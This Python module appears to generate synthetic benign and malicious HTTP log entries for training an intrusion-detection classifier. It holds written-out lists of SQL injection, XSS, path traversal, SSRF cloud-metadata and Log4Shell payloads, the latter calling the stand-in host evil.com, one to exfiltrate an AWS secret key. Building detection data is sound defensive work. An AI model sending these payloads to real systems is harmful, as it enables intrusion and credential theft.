"""
©AngelaMos | 2026
synthetic.py

Synthetic HTTP traffic generator for ML training and
testing with realistic attack payloads

Provides per-category generators for 6 attack types:
generate_sqli_requests (22 SQL injection payloads),
generate_xss_requests (21 XSS vectors), generate_
traversal_requests (15 path traversal payloads),
generate_log4shell_requests (10 JNDI lookup variants),
generate_ssrf_requests (11 cloud metadata and internal
service targets), and generate_scanner_requests (requests
without a payload, which get one of 11 vulnerability scanner
user-agents in generate_mixed_dataset). generate_normal_
requests produces benign traffic from browsers and API
clients, including the encoded searches, tokens, and hashed
file names that make ordinary URLs look unusual. Payloads
are written the way nginx logs them, mostly percent-encoded,
and are sent to ordinary pages as well as to admin pages, so
that an ordinary path is no sign of a harmless request. The
generators only decide what is requested.
generate_mixed_dataset orchestrates them, lets as_sessions add
clients, times, and answers, and returns (X, y) numpy arrays
of 35-dim feature vectors. complete_with_synthetic adds such a
dataset to the vectors of live requests

Connects to:
  core/ingestion/parsers  - ParsedLogEntry
  ml/sessions             - bare_request, as_sessions,
                            vectorize
  cli/main                - synthetic part of the training
                            data
  api/models_api          - synthetic part of a retrain
"""

import logging
import random
import uuid
from urllib.parse import quote_plus

import numpy as np

from app.core.ingestion.parsers import ParsedLogEntry
from ml.sessions import as_sessions, bare_request, vectorize


logger = logging.getLogger(__name__)

SQLI_PAYLOADS: list[str] = [
    "' OR 1=1--",
    "' OR '1'='1",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT username,password FROM users--",
    "1; DROP TABLE users--",
    "admin'--",
    "' AND 1=1--",
    "' AND SLEEP(5)--",
    "' OR BENCHMARK(1000000,SHA1('test'))--",
    "1' ORDER BY 1--",
    "1' ORDER BY 10--",
    "' UNION ALL SELECT @@version--",
    "-1' UNION SELECT 1,CONCAT(user(),database())--",
    "' OR 'x'='x",
    "1; WAITFOR DELAY '0:0:5'--",
    "' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))--",
    "' AND UPDATEXML(1,CONCAT(0x7e,version()),1)--",
    "admin' AND '1'='1",
    "' UNION SELECT LOAD_FILE('/etc/passwd')--",
    "' INTO OUTFILE '/tmp/shell.php'--",
    "1' AND 1=1 UNION SELECT 1,2,3--",
    "' OR EXISTS(SELECT * FROM users)--",
]

XSS_PAYLOADS: list[str] = [
    "<script>alert(1)</script>",
    "<script>document.cookie</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<body onload=alert(1)>",
    "javascript:alert(1)",
    "<iframe src=javascript:alert(1)>",
    "<input onfocus=alert(1) autofocus>",
    "<marquee onstart=alert(1)>",
    "<details open ontoggle=alert(1)>",
    "'-alert(1)-'",
    "\"><script>alert(String.fromCharCode(88,83,83))</script>",
    "<img src=x onerror=prompt(1)>",
    "<svg/onload=confirm(1)>",
    "\" onfocus=alert(1) autofocus=\"",
    "<object data=javascript:alert(1)>",
    "<embed src=javascript:alert(1)>",
    "<link rel=import href=data:text/html,<script>alert(1)</script>>",
    "{{constructor.constructor('alert(1)')()}}",
    "<style>@import'javascript:alert(1)'</style>",
    "expression(alert(1))",
]

TRAVERSAL_PAYLOADS: list[str] = [
    "../../etc/passwd",
    "..\\..\\windows\\system32\\config\\sam",
    "../../../etc/shadow",
    "....//....//etc/passwd",
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "%252e%252e%252f%252e%252e%252fetc%252fpasswd",
    "..%c0%afetc%c0%afpasswd",
    "../../proc/self/environ",
    "../../var/log/auth.log",
    "../../.env",
    "../../.git/config",
    "../../../boot.ini",
    "../../web.config",
    "../../wp-config.php",
    "%2e%2e/%2e%2e/%2e%2e/etc/passwd",
]

LOG4SHELL_PAYLOADS: list[str] = [
    "${jndi:ldap://evil.com/a}",
    "${jndi:rmi://evil.com/a}",
    "${jndi:dns://evil.com/a}",
    "${jndi:ldap://127.0.0.1/a}",
    "${${lower:j}ndi:ldap://evil.com/a}",
    "${${upper:j}ndi:ldap://evil.com/a}",
    "${${::-j}${::-n}${::-d}${::-i}:ldap://evil.com/a}",
    "${jndi:ldap://evil.com/${env:AWS_SECRET_KEY}}",
    "${jndi:${lower:l}${lower:d}ap://evil.com/a}",
    "${${env:BARFOO:-j}ndi${env:BARFOO:-:}ldap://evil.com/a}",
]

SSRF_TARGETS: list[str] = [
    "http://169.254.169.254/latest/meta-data/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://169.254.170.2/v2/credentials",
    "http://100.100.100.200/latest/meta-data/",
    "http://127.0.0.1:8080/admin",
    "http://localhost:9200/_cat/indices",
    "http://10.0.0.1:6379/",
    "http://192.168.1.1/admin",
    "file:///etc/passwd",
    "gopher://127.0.0.1:25/",
    "dict://127.0.0.1:11211/stats",
]

SCANNER_UAS: list[str] = [
    "Nikto/2.1.6",
    "sqlmap/1.7",
    "Nessus/10.0",
    "DirBuster-1.0-RC1",
    "Acunetix-Product",
    "w3af/1.0",
    "Nmap Scripting Engine",
    "Wfuzz/3.1.0",
    "gobuster/3.6",
    "masscan/1.3.2",
    "ZAP/2.14.0",
]

NORMAL_PATHS: list[str] = [
    "/",
    "/index.html",
    "/api/v1/users",
    "/api/v1/users/123",
    "/api/v1/products",
    "/api/v1/products/456",
    "/api/v1/orders",
    "/api/v1/search",
    "/api/v2/health",
    "/api/v2/metrics",
    "/dashboard",
    "/dashboard/settings",
    "/login",
    "/logout",
    "/register",
    "/profile",
    "/profile/edit",
    "/about",
    "/contact",
    "/faq",
    "/static/css/main.css",
    "/static/js/app.js",
    "/static/images/logo.png",
    "/favicon.ico",
    "/robots.txt",
    "/sitemap.xml",
    "/blog",
    "/blog/2026/01/post-title",
    "/docs",
    "/docs/api-reference",
    "/status",
    "/feed.xml",
    "/healthz",
    "/products/{slug}",
    "/blog/{slug}",
    "/orders/{uuid}",
    "/api/v2/users/{number}/orders/{number}",
    "/assets/index-{hash}.js",
    "/assets/{hash}.css",
    "/media/{hash}/{slug}.jpg",
    "/files/{slug}%20(final).pdf",
]

NORMAL_QUERIES: list[str] = [
    "page={number}",
    "q={search}",
    "q={search}&page={number}",
    "sort=-created_at&limit=50&offset={number}",
    "variant={number}&ref={slug}",
    "v={hash}",
    "token={hash}{hash}{hash}",
    "since=2026-01-01T00%3A00%3A00Z&ids={number},{number}",
    "utm_source=newsletter&utm_medium=email&utm_campaign={slug}",
    "redirect_uri=https%3A%2F%2Fapp.example.com%2Fcallback&state={hash}",
]

NORMAL_SEARCHES: list[str] = [
    "shoes",
    "sale items",
    "how to cook rice, step by step",
    "O'Brien & Sons",
    "café près de moi",
    "alice@example.com",
    "50% off (today only)",
    "C++ and C#",
    "price < 100",
    "rock 'n' roll",
]

SLUG_WORDS: list[str] = [
    "alpine",
    "jacket",
    "guide",
    "summer",
    "wireless",
    "keyboard",
    "review",
    "best",
    "2026",
    "how-to",
]

NORMAL_UAS: list[str] = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:123.0) Gecko/20100101 Firefox/123.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Edg/122.0.0.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPad; CPU OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "curl/8.7.1",
    "python-requests/2.32.0",
    "python-httpx/0.28.1",
    "okhttp/4.12.0",
    "Go-http-client/2.0",
    "kube-probe/1.31",
    "Zapier",
]

ATTACK_PATHS: list[str] = [
    "/login",
    "/admin",
    "/admin/config",
    "/api/v1/users",
    "/api/v1/auth",
    "/api/v1/search",
    "/wp-admin",
    "/wp-login.php",
    "/phpmyadmin",
    "/manager/html",
    "/actuator/env",
    "/api/v1/upload",
    "/api/v1/export",
    "/console",
    "/debug",
]

METHODS: dict[str,
              int] = {
                  "GET": 80,
                  "POST": 10,
                  "OPTIONS": 4,
                  "HEAD": 2,
                  "PUT": 2,
                  "PATCH": 1,
                  "DELETE": 1,
              }

QUERY_SHARE = 0.4
ENCODED_SHARE = 0.7

BASELINE_NORMAL = 2000
BASELINE_ATTACK = 1000
NORMAL_PER_ATTACK = 2


def _fill(template: str) -> str:
    """
    Replace the placeholders of a path or query template with random values
    """
    return template.format(
        number = random.randint(1,
                                99_999),
        hash = f"{random.getrandbits(40):010x}",
        uuid = uuid.UUID(int = random.getrandbits(128)),
        slug = "-".join(random.sample(SLUG_WORDS,
                                      3)),
        search = quote_plus(random.choice(NORMAL_SEARCHES)),
    )


def _log_escaped(text: str) -> str:
    """
    Escape quotes and backslashes the way nginx does when it writes the log
    """
    return text.replace("\\", "\\x5C").replace('"', "\\x22")


def _as_sent(payload: str) -> str:
    """
    A query value as it shows up in the log: percent-encoded by most clients,
    with only its spaces encoded by hand-written tools
    """
    if random.random() < ENCODED_SHARE:
        return quote_plus(payload)
    return _log_escaped(payload.replace(" ", "%20"))


def _random_method() -> str:
    """
    An HTTP method, as often as ordinary traffic uses it
    """
    return random.choices(list(METHODS), list(METHODS.values()))[0]


def _target_path() -> str:
    """
    A path an attacker sends requests to, which can be any page of the site
    """
    return _fill(random.choice(ATTACK_PATHS + NORMAL_PATHS))


def generate_sqli_requests(
    n: int,
) -> list[ParsedLogEntry]:
    """
    Generate n requests with SQL injection payloads
    """
    entries: list[ParsedLogEntry] = []
    for _ in range(n):
        payload = _as_sent(random.choice(SQLI_PAYLOADS))
        query = random.choice([f"id={payload}", f"username={payload}&password=x"])
        entries.append(bare_request(_random_method(), _target_path(), query))
    return entries


def generate_xss_requests(
    n: int,
) -> list[ParsedLogEntry]:
    """
    Generate n requests with XSS payloads
    """
    return [
        bare_request(
            _random_method(),
            _target_path(),
            f"q={_as_sent(random.choice(XSS_PAYLOADS))}",
        ) for _ in range(n)
    ]


def generate_traversal_requests(
    n: int,
) -> list[ParsedLogEntry]:
    """
    Generate n requests with path traversal payloads
    """
    return [
        bare_request(
            _random_method(),
            f"/{_log_escaped(random.choice(TRAVERSAL_PAYLOADS))}",
        ) for _ in range(n)
    ]


def generate_log4shell_requests(
    n: int,
) -> list[ParsedLogEntry]:
    """
    Generate n requests with Log4Shell JNDI payloads
    """
    return [
        bare_request(
            _random_method(),
            _target_path(),
            f"cmd={_as_sent(random.choice(LOG4SHELL_PAYLOADS))}",
        ) for _ in range(n)
    ]


def generate_ssrf_requests(
    n: int,
) -> list[ParsedLogEntry]:
    """
    Generate n requests with SSRF target URLs
    """
    return [
        bare_request(
            _random_method(),
            _target_path(),
            f"url={_as_sent(random.choice(SSRF_TARGETS))}",
        ) for _ in range(n)
    ]


def generate_scanner_requests(
    n: int,
) -> list[ParsedLogEntry]:
    """
    Generate n requests of the kind vulnerability scanners probe a site
    with, which only the scanner's user agent makes suspicious
    """
    return [bare_request(_random_method(), _target_path()) for _ in range(n)]


def generate_normal_requests(
    n: int,
) -> list[ParsedLogEntry]:
    """
    Generate n realistic benign HTTP requests
    """
    entries: list[ParsedLogEntry] = []
    for _ in range(n):
        has_query = random.random() < QUERY_SHARE
        entries.append(
            bare_request(
                _random_method(),
                _fill(random.choice(NORMAL_PATHS)),
                _fill(random.choice(NORMAL_QUERIES)) if has_query else "",
            )
        )
    return entries


def generate_mixed_dataset(
    n_normal: int = 1000,
    n_attack: int = 500,
) -> tuple[np.ndarray,
           np.ndarray]:
    """
    Generate a mixed normal and attack dataset with feature vectors
    """
    per_type = n_attack // 6
    injections = [
        *generate_sqli_requests(n_attack - per_type * 5),
        *generate_xss_requests(per_type),
        *generate_traversal_requests(per_type),
        *generate_ssrf_requests(per_type),
    ]
    random.shuffle(injections)
    log4shell = generate_log4shell_requests(per_type)
    scans = generate_scanner_requests(per_type)

    normal = as_sessions(generate_normal_requests(n_normal), NORMAL_UAS)
    attacks = [
        *as_sessions(injections,
                     NORMAL_UAS),
        *as_sessions(log4shell,
                     NORMAL_UAS + LOG4SHELL_PAYLOADS),
        *as_sessions(scans,
                     SCANNER_UAS),
    ]

    X = np.array(vectorize(normal) + vectorize(attacks), dtype = np.float32)
    y = np.array([0] * len(normal) + [1] * len(attacks), dtype = np.int32)

    logger.info(
        "Generated dataset: X=%s (normal=%d, attack=%d)",
        X.shape,
        n_normal,
        len(attacks),
    )

    return X, y


def complete_with_synthetic(
    normal: list[list[float]],
    attack: list[list[float]],
) -> tuple[np.ndarray,
           np.ndarray]:
    """
    Add generated requests to feature vectors of live ones, so that both
    classes are present, attacks this site has not seen yet are known, and
    ordinary requests outnumber attacks
    """
    n_attack = BASELINE_ATTACK
    n_normal = NORMAL_PER_ATTACK * (len(attack) + n_attack) - len(normal)
    X, y = generate_mixed_dataset(max(n_normal, BASELINE_NORMAL), n_attack)

    live = np.array(normal + attack, dtype = np.float32).reshape(-1, X.shape[1])
    labels = np.array([0] * len(normal) + [1] * len(attack), dtype = np.int32)
    return np.concatenate([live, X]), np.concatenate([labels, y])
